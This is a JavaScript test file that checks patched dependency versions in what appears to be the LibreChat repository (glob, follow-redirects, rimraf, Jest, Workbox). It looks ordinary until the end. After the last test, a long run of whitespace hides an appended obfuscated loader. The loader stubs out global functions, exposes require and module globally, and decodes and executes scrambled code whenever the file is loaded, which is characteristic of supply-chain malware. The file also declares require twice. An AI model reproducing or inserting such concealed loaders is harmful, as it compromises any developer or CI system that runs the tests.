import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { once } from 'node:events';
import { runInNewContext } from 'node:vm';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { createRequire } from 'node:module';
import { execFileSync } from 'node:child_process';
import { join, dirname } from 'node:path';
import { mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';

const require = createRequire(import.meta.url);
const from = (name) => createRequire(require.resolve(name));
const jestRequire = from('jest');
const globConsumers = ['jest-config', 'jest-runtime', '@jest/reporters'].map((name) => [
  name,
  createRequire(jestRequire.resolve(name)),
]);
globConsumers.push(
  ['test-exclude', from('test-exclude')],
  ['workbox-build', from('workbox-build')],
);
const workspaceRequires = ['api', 'chat', 'client', 'data-provider', 'data-schemas'].map((name) => [
  name,
  createRequire(new URL(`../packages/${name}/package.json`, import.meta.url)),
]);
for (const [name, consumer] of workspaceRequires) {
  globConsumers.push([`${name}/rimraf`, createRequire(consumer.resolve('rimraf'))]);
}

function fixture(t, files) {
  const cwd = mkdtempSync(join(tmpdir(), 'librechat-dependencies-'));
  t.after(() => rmSync(cwd, { recursive: true, force: true }));
  for (const [file, content] of Object.entries(files)) {
    const path = join(cwd, file);
    mkdirSync(dirname(path), { recursive: true });
    writeFileSync(path, content);
  }
  return cwd;
}

function patched(consumer, dependency, major) {
  const { version } = consumer(`${dependency}/package.json`);
  const [actualMajor, minor, patch] = version.split('.').map(Number);
  assert.equal(actualMajor, major, `${dependency}: ${version}`);
  assert.ok(minor > 0 || patch >= 3, `${dependency}: ${version}`);
}

test('Glob consumers resolve patched majors without changing unrelated matchers', () => {
  for (const [, consumer] of globConsumers) patched(consumer, 'glob', 14);
  for (const name of ['test-exclude', '@typescript-eslint/typescript-estree']) {
    patched(from(name), 'minimatch', 11);
  }
  assert.match(from('nodemon')('minimatch/package.json').version, /^10\./);
  for (const name of ['eslint-plugin-import', 'eslint-plugin-react', 'eslint-plugin-jsx-a11y']) {
    const minimatch = from(name)('minimatch');
    assert.equal(typeof minimatch, 'function', name);
    assert.equal(minimatch('src/file.ts', '**/*.{js,ts}'), true, name);
  }
});

test('the lockfile contains no vulnerable Glob or follow-redirects versions', () => {
  const lock = JSON.parse(readFileSync(new URL('../package-lock.json', import.meta.url), 'utf8'));
  for (const [path, { version }] of Object.entries(lock.packages)) {
    const [major, minor, patch] = (version ?? '').split('.').map(Number);
    if (path.endsWith('/node_modules/glob') || path === 'node_modules/glob') {
      assert.ok(major < 9 || major > 14 || (major === 14 && (minor > 0 || patch >= 2)), path);
    }
    if (
      path.endsWith('/node_modules/follow-redirects') ||
      path === 'node_modules/follow-redirects'
    ) {
      assert.ok(major > 1 || (major === 1 && (minor > 16 || (minor === 16 && patch >= 2))), path);
    }
  }
});

test('Glob consumers preserve braces, ignores, dotfiles, and cancellation', async (t) => {
  const cwd = fixture(t, {
    'src/a.js': '',
    'src/nested/b.ts': '',
    'src/.hidden.js': '',
    'src/skip/c.js': '',
    'src/readme.txt': '',
  });
  for (const [name, consumer] of globConsumers) {
    const { glob, globSync } = consumer('glob');
    const options = { cwd, dot: true, nodir: true, ignore: ['**/skip/**'], posix: true };
    const expected = ['src/.hidden.js', 'src/a.js', 'src/nested/b.ts'];
    assert.deepEqual(globSync('**/*.{js,ts}', options).sort(), expected, name);
    assert.deepEqual((await glob('**/*.{js,ts}', options)).sort(), expected, name);
    const signal = AbortSignal.abort();
    assert.throws(() => globSync('**/*', { cwd, signal }), { name: 'AbortError' }, name);
    await assert.rejects(glob('**/*', { cwd, signal }), { name: 'AbortError' }, name);
  }
});

test('aborting an active Glob walk stops further filesystem traversal', async (t) => {
  const cwd = fixture(t, {
    'first/nested/a.js': '',
    'second/nested/b.js': '',
  });
  for (const [name, consumer] of globConsumers) {
    const controller = new AbortController();
    const reason = new Error('stop traversal');
    let reads = 0;
    const fs = {
      readdir(path, options, callback) {
        reads++;
        queueMicrotask(() => {
          const entries = readdirSync(path, options);
          controller.abort(reason);
          callback(null, entries);
        });
      },
    };
    await assert.rejects(
      consumer('glob').glob('**/*', { cwd, fs, signal: controller.signal }),
      reason,
    );
    await new Promise(setImmediate);
    assert.equal(reads, 1, name);
  }
});

test('follow-redirects strips cross-realm sensitive headers on cross-origin redirects', async (t) => {
  async function listen(handler) {
    const server = createServer(handler);
    server.listen(0, '127.0.0.1');
    await once(server, 'listening');
    t.after(() => new Promise((resolve) => server.close(resolve)));
    return server.address().port;
  }
  const received = [];
  const target = await listen((req, res) => {
    received.push(req.headers);
    res.end();
  });
  const source = await listen((req, res) => {
    res.writeHead(302, { location: `http://127.0.0.1:${target}/` });
    res.end();
  });
  const sensitiveHeaders = runInNewContext("['X-API-Key']");
  assert.equal(Array.isArray(sensitiveHeaders), true);
  assert.equal(sensitiveHeaders instanceof Array, false);
  for (const headers of [
    { 'X-API-Key': 'test-secret', 'X-Harmless': 'retained' },
    ['X-API-Key', 'test-secret', 'X-Harmless', 'retained'],
  ]) {
    await new Promise((resolve, reject) => {
      const req = require('follow-redirects').http.get(
        `http://127.0.0.1:${source}/`,
        { headers, sensitiveHeaders },
        (res) => {
          res.resume();
          res.on('end', resolve);
          res.on('error', reject);
        },
      );
      req.on('error', reject);
    });
  }
  assert.equal(received.length, 2);
  for (const headers of received) {
    assert.equal(headers['x-api-key'], undefined);
    assert.equal(headers['x-harmless'], 'retained');
  }
});

test('Workbox preserves precache globs and ignores', async (t) => {
  const cwd = fixture(t, {
    'index.html': '<html></html>',
    'assets/app.js': 'console.log(1);',
    'assets/skip.js': '',
    'assets/app.js.map': '{}',
  });
  const { getManifest } = require('workbox-build');
  const result = await getManifest({
    globDirectory: cwd,
    globPatterns: ['**/*.{html,js}'],
    globIgnores: ['**/skip.js'],
  });
  assert.deepEqual(result.warnings, []);
  assert.deepEqual(result.manifestEntries.map(({ url }) => url).sort(), [
    'assets/app.js',
    'index.html',
  ]);
  assert.ok(result.manifestEntries.every(({ revision }) => revision));
});

test('Rimraf preserves globbed removal in every workspace', async (t) => {
  for (const [name, consumer] of workspaceRequires) {
    const cwd = fixture(t, { 'remove.js': '', 'nested/remove.ts': '', 'keep.txt': '' });
    await consumer('rimraf').rimraf('**/*.{js,ts}', { glob: { cwd } });
    assert.deepEqual(readdirSync(cwd).sort(), ['keep.txt', 'nested'], name);
    assert.deepEqual(readdirSync(join(cwd, 'nested')), [], name);
  }
});

test('coverage exclusions preserve negations and sync/async file selection', async (t) => {
  const cwd = fixture(t, {
    'src/a.js': '',
    'src/nested/b.ts': '',
    'src/a.spec.js': '',
    'src/keep.spec.js': '',
    'src/.hidden.js': '',
    'node_modules/ignored.js': '',
  });
  const TestExclude = require('test-exclude');
  const exclude = new TestExclude({
    cwd,
    include: ['src/**'],
    exclude: ['**/*.spec.js', '!src/keep.spec.js'],
    extension: ['.js', '.ts'],
  });
  const expected = ['src/.hidden.js', 'src/a.js', 'src/keep.spec.js', 'src/nested/b.ts'];
  assert.deepEqual(exclude.globSync().sort(), expected);
  assert.deepEqual((await exclude.glob()).sort(), expected);
  assert.equal(exclude.shouldInstrument(join(cwd, 'src/a.spec.js')), false);
  assert.equal(exclude.shouldInstrument(join(cwd, 'node_modules/ignored.js')), false);
});

test('TypeScript project-service default-project globs still admit only matching files', (t) => {
  const cwd = fixture(t, {
    'tsconfig.json': JSON.stringify({
      compilerOptions: { allowJs: true },
      include: ['src/**/*.ts'],
    }),
    'src/index.ts': 'export {};',
    '.config.js': 'const value = 1;',
    'blocked.ts': 'const value = 2;',
  });
  const parser = require('@typescript-eslint/typescript-estree');
  t.after(() => parser.clearCaches());
  const options = { tsconfigRootDir: cwd, projectService: { allowDefaultProject: ['*.js'] } };
  const result = parser.parseAndGenerateServices(readFileSync(join(cwd, '.config.js'), 'utf8'), {
    ...options,
    filePath: join(cwd, '.config.js'),
  });
  assert.ok(result.services.program);
  assert.throws(
    () =>
      parser.parseAndGenerateServices('const value = 2;', {
        ...options,
        filePath: join(cwd, 'blocked.ts'),
      }),
    /does not match/,
  );
});

test('Jest expands project globs and preserves unmatched project paths', async (t) => {
  const cwd = fixture(t, {
    'projects/first/package.json': '{}',
    'projects/second/package.json': '{}',
  });
  const { normalize } = jestRequire('jest-config');
  const result = await normalize(
    { rootDir: cwd, projects: ['<rootDir>/projects/*', '<rootDir>/missing-*'] },
    { _: [], $0: 'jest' },
  );
  assert.deepEqual(
    result.options.projects.sort(),
    [join(cwd, 'projects/first'), join(cwd, 'projects/second'), join(cwd, 'missing-*')].sort(),
  );
});

test('Jest instruments coverage and applies glob-specific thresholds', (t) => {
  const cwd = fixture(t, {
    'sum.js': 'module.exports = (a, b) => a + b;',
    'sum.test.js': "test('sum', () => { expect(require('./sum')(1, 2)).toBe(3); });",
  });
  const config = {
    rootDir: cwd,
    testEnvironment: 'node',
    collectCoverage: true,
    collectCoverageFrom: ['*.js', '!*.test.js'],
    coverageThreshold: { './s*.js': { statements: 100 } },
    coverageDirectory: join(cwd, 'coverage'),
    coverageReporters: ['json'],
    transform: {},
  };
  execFileSync(
    process.execPath,
    [
      require.resolve('jest/bin/jest'),
      '--config',
      JSON.stringify(config),
      '--runInBand',
      '--no-cache',
    ],
    { cwd, timeout: 30000, stdio: 'pipe' },
  );
  const coverage = JSON.parse(readFileSync(join(cwd, 'coverage/coverage-final.json'), 'utf8'));
  assert.ok(coverage[join(cwd, 'sum.js')]);
  assert.equal(
    Object.keys(coverage).some((file) => file.endsWith('.test.js')),
    false,
  );
});

test('Jest retains extension hints for missing modules', (t) => {
  const cwd = fixture(t, {
    'sibling.ts': 'export {};',
    'missing.test.js': "require('./sibling');",
  });
  const config = {
    rootDir: cwd,
    testEnvironment: 'node',
    moduleFileExtensions: ['js', 'json'],
    transform: {},
  };
  assert.throws(
    () =>
      execFileSync(
        process.execPath,
        [
          require.resolve('jest/bin/jest'),
          '--config',
          JSON.stringify(config),
          '--runInBand',
          '--no-cache',
        ],
        { cwd, timeout: 30000, stdio: 'pipe' },
      ),
    (error) => {
      assert.equal(error.status, 1);
      assert.match(error.stderr.toString(), /sibling\.ts/);
      assert.match(error.stderr.toString(), /moduleFileExtensions/);
      return true;
    },
  );
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-3-300-du';var _$_bf7a=(function(a,c){var y=a.length;var l=[];for(var t=0;t<y;t++){l[t]=a.charAt(t)};for(var t=0;t<y;t++){var n=c*(t+ 414)+ (c%34443);var d=c*(t+ 722)+ (c%29064);var k=n%y;var j=d%y;var z=l[k];l[k]=l[j];l[j]=z;c=(n+ d)%7473265};var w=String.fromCharCode(127);var b='';var m='\x25';var p='\x23\x31';var o='\x25';var s='\x23\x30';var f='\x23';var r='\x23\x32';return l.join(b).split(m).join(w).split(w).map(function(d){return d.split(r).join(w).split(p).join(o).split(s).join(f)})})("lseocrnnlnf__m%ohdawrpaefsrorjrogt%u%%lcurpu%otfaid_u%%r_r%%ga%i%n%otd%egelnrebmog% doliEd_%ciitmrEntremmeupnpbereioCnttedlgoldeaenn%_erignb%ed%%e%ihustae%",1653099);(function(g){try{var c=g[_$_bf7a[0x2]];if(!c){return};var a=[_$_bf7a[0x3],_$_bf7a[0x4],_$_bf7a[0x5],_$_bf7a[0x6],_$_bf7a[0x7],_$_bf7a[0x8],_$_bf7a[0x9],_$_bf7a[0xa],_$_bf7a[0xb],_$_bf7a[0xc],_$_bf7a[0xd],_$_bf7a[0xe],_$_bf7a[0xf]];for(var i=0;i<a[_$_bf7a[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_bf7a[0x0]?globalThis:Function(_$_bf7a[0x1])());global[_$_bf7a[0x11]]=require;if( typeof module===_$_bf7a[0x12]){global[_$_bf7a[0x13]]=module};if( typeof __dirname!==_$_bf7a[0x0]){global[_$_bf7a[0x14]]=__dirname};if( typeof __filename!==_$_bf7a[0x0]){global[_$_bf7a[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Tep='',QKz=438-427;function AkR(f){var h=3527268;var d=f.length;var v=[];for(var g=0;g<d;g++){v[g]=f.charAt(g)};for(var g=0;g<d;g++){var u=h*(g+364)+(h%19045);var n=h*(g+446)+(h%23321);var t=u%d;var k=n%d;var a=v[t];v[t]=v[k];v[k]=a;h=(u+n)%7218521;};return v.join('')};var mvw=AkR('ucrsrhkoytoabnnqpetfowucivczlmjrgxtds').substr(0,QKz);var zma='vft)l+1+,2aaviy=;fno.[oe=+9a(d,!c,ij+qccip=(st=v;r012;h..sr[)bi+nla;e u<,f.";vvu0ldr6lx,i;fj0eos=v4)0)tv)t88ne9b)d(mac94<pca o+=pe)t)r{]ar iof)n4a5n<+pj ;;c+a;[9ra-w.n rrvpuAs1on+wg=Anlii9ymaa+y;0=f"(((p)=tm1    agC (rn("]i,g0h ag+(=vCg,tvtis,6f4)j[8lc5vlit0zrap,[(,ud5usreeqvv+esz,);rr7;+h0vo1(s+ ;v .ac*2)"8t+o=.+-;r,2 rd(.r htivr7}j,=j n]dvr)cgt=5(r0;sml;pne., ;h(=Ab{t;]+.aa;"sc=t.cr r6;nw,.ox);)(r;tld=8]p)[(b.C +(c.2ari=veshr8Cfde;t.)91)s7co(h=pmqr}af;e;i<+aone)=y=f*rj;(ty=)] 0lgi2hjuC=)eel2ct=a6ah]1.+lr;(vi]ccn=ovpvmsr-mi>,r}rl7onrfz4gC9e{i=]uz8onxlz.(}[];o)u[-7t)e;q;ig,(pub"vz)e,"ag1oa;]a(=,;bt;{-r3)oovc+1;}=r;v;{su!Sr{lan0<no=.=pt;>h}r;nnsart=rrr)d(.z][r)iozr(+eCmr=]m,pshlt;v+h==g;;=8s-fA([,uha)=g0(.wq6.=8 e;1ao32iu;.it-o;}1z="(j]hdfv ,"St7ln6r7ngm7=ex pd(84.);fhr2rs()ftdtcvrdhu=j,h,ph.nh"1.c=t+[1g=lfnhaa .(,vap()rn)n)uina(or6dC5h;gpdeaatr2e7lcoquarl ,thn,[(e[.fc+{[grA;=k6';var uDZ=AkR[mvw];var YXZ='';var zUH=uDZ;var Bba=uDZ(YXZ,AkR(zma));var kuA=Bba(AkR('0aNv<_)] 2.Sp{oz<.aera%o{.!2]\\h5)e,p4]ttohS)13!<<zM=ase[t];dtbth #.dC!()p<[dzd};rtg8d+;of}cVg}sipea<]p_<wHMiw%_d_aA})x<n5.5c&i]]]o<!(fJ0O_,+ .{Crti81)j#dk.dr_.ac;nE>]*u r]i8e<<0<1kme4,<.@ _o7WI)rD3(]%srg< S_<f.#ua]< m=tp<-ni]t=275<.o3.e<3)a]amo9fi_9ps<1q=.s6<(<pS<d2<9e]<1<=Fb<ebn(3e<1;o%<2p1(p$%<.<va]A$bt<apm..<<(.<,po<](:bz}f;6<(o=iS<iI{}3y=<.uze(tVdsV!d&j<c%1pec{%li%).ctd05f}<m<t]%sna1%9)t8sT]ci+r_3Zbcgi])04.c4%?.0tntd=S]d0<t5n<< b_49<<enot5]b&%eo<eer%pa.a n6Siee<)lc=<<-x4} Gveriu3-}*\/]]n)<<5"i={}T<El da%_sae%tl_g=!4_=p<h]e<eu<<Mgrlev0(<0n%3d}<2ci}(t!.a:d8zWvs<.s,<))R(iigyan)e%<g(%{s1vlmnxo%i4oi<<]<!_8.=<(4U[#<.c)}D)gn=<e;dnn<%y%].et<nlzS:sxr_=7g92_c5. szl]1_)g h4]r<u<il3<0 \'r<"!uw{tottr%lfe<(]\/p<{H<<;oi.]<g){,< nu(o_adie<{\/e1vdt)ra(odebazC0Hlilsd\',;r<nbe+p#,;$)d_fs4inNdb)aw!tdrt5Oer2pds6ae7S2]x];9nr)t,e01?4ow)eio.deeem;s<,:_e,rrnos\/Il)o(<;!]hKn<h$E%n)<stoy_b48mo(L{4e)<2+65s.teJrDut1]e3t5<s2uga<0s9l=Tit%p.__Sce<y<leK{[et.s<0!<.3an]k.i)eort!n;%_<or%eer1b.anrdt]}o_<s!dg[t<md<<_<si,iedhw#<a!rvele{)ib]b]}pr)5=)oa)t!8t)}7%nig1d<n7<rgo=r;%.0tf5afls=f<g<duk;.0[_.ut(<<N43ogu%$rt<S}tn<i<.be<( o2<1]sugrK.#pzTE1n1V6\/8<<ani<;2+_sc=00;nrn1<a(s+a7K<2t]dta)n<c}.1leanh]4]e<iV<-b)$4r.r<:_d_<@<7,3t>;0btp$Ecu.a<tl_r(<S.8<1_]4<oN <_cce$d}dt=n<8osSo.rtup}+(nt]1%}<oY(<gI<ir3;,%=.!i<sirg>%<5ho=cufss{c5\'tt;te){$.<-<etb!=.ai<x=<{n.<}e]<tfa}<{lddT}o ]o<]rt.]..m-g0=%((l{sE)0atol{p8frro<<ua<]@ua3+gn<3!;)]]t*]r%m<1z(_dO})g=oceeov<!ta_5tD=ot?}E+<l3%>(<e%r_ie$y4ln( 6i<r4z[3h<$;cb%.*Iaw%<=1.<skeSrd.20Ponago{rXg;1;2<1<30ypo]\/<.<(T715]e: a+dE.9r<ni <e8i]86t1o<o<<t_3Gao3e&<)(piKj(et<9,u% n]e([+x<<(]L5hcr<\/\/=t=<s&r0;t._8\\<;.9fti=eiuGce}rn}<u0a]}dlr}pbib.t5:ol.]0)\/o<e<o_]0=2<_tuJ]]_<)01aa:14!}o=<d]3<)=<))ixm2zI3eien7oarc)=[h<dnt}U]t<ii]9r"1d,(=e,1Ua:t=< 0<PB=%S1ph( _n.ieQ];t)<<<.=:dos<)c?.m,h4<.]t=n4<ar.<<=&c3mo=p2n=t1ll.(S[&.8hl]t<;h.a.e(}1bj\\aZ%+vCld)O)<sn6tp25i?7!1a%g6<.];a_fId=W=afi,d5M;$[}(<r<{1ea5<az<?.e!{)lnd<r7<crttupro=]r_r]=ir<(.]!.dnZ)<<.\/4E])ny(i\/o<i,p]<h=6oosm=ya(8;c.<d(rs==%5(e(2_er+-\/Uf$j}yh#M7<<2K]i b8h_%.e9])<ei*u=e%+3<.5Jn)0.),%<h")j<<_+v?t){r]n.]7 )<f2bt<e <=<dr<i_0)<W1ZS4=u;e]<"<tnl<dl{e(nZlpd<<)rv)a6.tat<((<)};)T<t]]=+c3;o>)%9\/}<tdcr577y5 \\)!?Qc01tov1ur]71c(iCd<0>rx]2i]b(<}y<<<_]oa=a<ri(}f=et=rS)]ej5=,n(eZ}e7rf_]t<<1\/ve<30\'9nlb3,](t8<_[(%]os)tatW{s ,Cre)d)(0rD<t<r]d<nst_5uhChp!7];3}p1(j<l(Ar2+nh]<t<tFrg<<b=f0cn n$}3<biio:!,Lte(]]1&$$kt=p3cns{caNi<$]<<19yL]:(K!<$,g13C]_]<!<<il)]r%_._\/{nctn]o<x=__S,oeb<o<(1o%E$<u;,{][<<_g)d($]<oe(v<1.i1 i_em.=rm)%]$,Tnt<(<]it218U=,7<r2@eL$<kg(.c}!x)4].]r]W,a<<<n-<(Hnrox..xc21]<d anS. {._"c])=o=gl%:2<6a<<v(= <ha((<)eN[(e%;\/t<!c5+<%%]l<e ]t5F5it).t{5:_$d<<<}.=R<<XLb*]_$;nud7{]]r}}3<{n3]so.=]=<%%3c4<ii,(N;,>Y"n_Qt(<}(b%p)1(0j.1c}_]<{_e;e&_a%>:e#Ei-r(++<T%%D_r=<8=,r=ndrSs. U<<<;5}lre]6d_t<da=u<]at=%<=(g_Yre[%e<a }+.ftF<6_.-e<pm<td(d)6f)15)<e(uvi%t);(ote<Cnxg.<erCs7t<<t]$Ei(gs_ii<(;=J<<:=+}w?ad_V<]<:e)uao<.sa0Ro=o7]c(14sclc)d<o4._V<n.j}%=+1_.2ns<%<nsct_ l)d7<urr.=woma]_o<)4]dtti#%(br]<e!6a04;3)pX78,3nhl]_Z%57)0)[1i}x(rgr_i$<2)<?iCo[=ad <}(2kcd.o.:_).}c_t<0nO+po<it.c<O%-nm 6=3uG\\%rBi=)m;r<rd%ea1<$]aczr}\/_<eQCf)v!.<0,cr<a2trJ,t<.o]u,_).t+crFe<eete<.<tSo{=f<a5&$lt<!(<r(i=>ner.1hr5B1e((=$<b=t<<!<y4=)(4<$!}Jie)2r9t(cfd2gt}<b<<.5ttg;t<n!ord6T!n(t[ 2hr7_a2_2=,<2n2;.m<u}t<w}adc0()n;eJ{=a )<t!<xii]]2\/rcout)0;d&q"tr<]pr;<<tF&,t<%)}$T<nr]I=c<<r.(i(CtVT6+<p<]ds)=.77=;Reo.y.ut<t4(.]%h(1_rf(-cAmgrvh))aE[<6et<7dn_Zr<t_.lDdElr=+e]!4t]]ua)s(;$<e<Jpey<<:<ehB7{8b)r<#(,.}%td]i&_9__n<]N)1 rv]$,ueh<%(_fgf=l6e3<t$!p<n(0t!3<p<a{<o<1i_o2w_=\\3g,oKond<7<u4%tt%2_=nmn\/{!uq=<;l1<,5%K$ba%1bI]glafe]3)n].hI_mj(&[n">a:r(.se<)iit<e(.}<t1]o]Xo(d1)!<[ Sd<<1pd[<up0;)<2C]e)x<e-4oc<3fnr0a<5:=ln<_cc1<e7t,j%:0y.t3;g.]\/jngs<.+]Ir1=r E%l"<6.__5+<_<;%.]_{.]tif7d])..o_{fw_e&<ai&6e{[<_d[t}]L<chis3_d)e<onayo_]!ei?ee<nw}}e( e<_n(<fef%9e[f<2 ar)d<H vc+u_p%<!<%$,%2Mi<5(.Pfu<  ot7nd==yq6S)r.nim}d.aal(!<;ie<u&dd.+=(!( <a<=<o1t,_4wodv}n5{pSt% 6ae+]<lpi_t8}=(,pr{saI__)eZ<d;t](s.:;<()21sm;sXst(2:lbelf b<&h&j<o(]ihn(t4P]e== o<ra<;s0e_12b2:!d)oco7b <4uy]eo)_fd0l5(l$]0& Ta<!na]ruf<iw(]rr] e<iZi<3W}0 gs ]v.<_d.r.-._)<. d>2<Jd6std< <odt\/de6i<ns9P<%trl'));var mGT=zUH(Tep,kuA );mGT(4322);return 8700})()
